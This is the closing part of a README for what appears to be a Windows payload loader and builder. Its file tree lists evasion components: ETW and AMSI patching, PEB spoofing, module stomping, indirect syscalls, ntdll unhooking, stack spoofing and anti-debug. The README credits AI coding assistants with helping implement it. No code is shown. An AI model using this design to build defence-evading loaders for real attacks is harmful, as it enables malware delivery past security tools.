    ├── ModuleStomping.c/h   — ModuleStomp_Alloc / ModuleOverload_Alloc
    ├── Opsec.c/h            — ETW patch, AMSI patch, PEB spoof
    ├── Payload.c/h          — EnumResourceNamesW payload lookup, metadata decrypt, decompress
    ├── StubNtApi.c          — Sys_Nt* wrappers → HellsHall
    ├── Structs.h            — NT structs (no DDK)
    ├── Syscalls.c/h         — FreshyCalls SSN sort, syscall;ret trampoline in ntdll .text
    ├── TlsCallback.c        — pre-EP anti-debug, sets a flag (EntryPoint decides)
    ├── Unhooker.c/h         - optional \KnownDlls\ .text restore (--unhook / --unhook-all)
    └── StackSpoof.c/h       — gadget pool + per-call synthetic stack configs
└── GUI/                     — native dashboard over Builder.exe (Win32 + OpenGL3 + Dear ImGui, no deps)
    ├── src/                 — app state, services (ArgBuilder/Runner/stores), screens, theme, JSON parser
    ├── third_party/imgui/   — Dear ImGui sources (vendored)
    └── tests/               — console unit-test runner (plain asserts, no framework)
```

</details>

---

## Dependencies

- Windows 10/11 x64 target
- Visual Studio 2022 (MSVC v143) — no external libraries
- Stub: zero CRT dependency (`/NODEFAULTLIB`), no `malloc`/`free`, no `<string.h>`

---

**Maintained by: Razz** | Built for opsec-conscious security research and fun

*Assistance in implementation done with Claude Code and Kimi K3*

---

## License

[MIT](LICENSE) — authorized use only. See `LICENSE` for the full disclaimer.
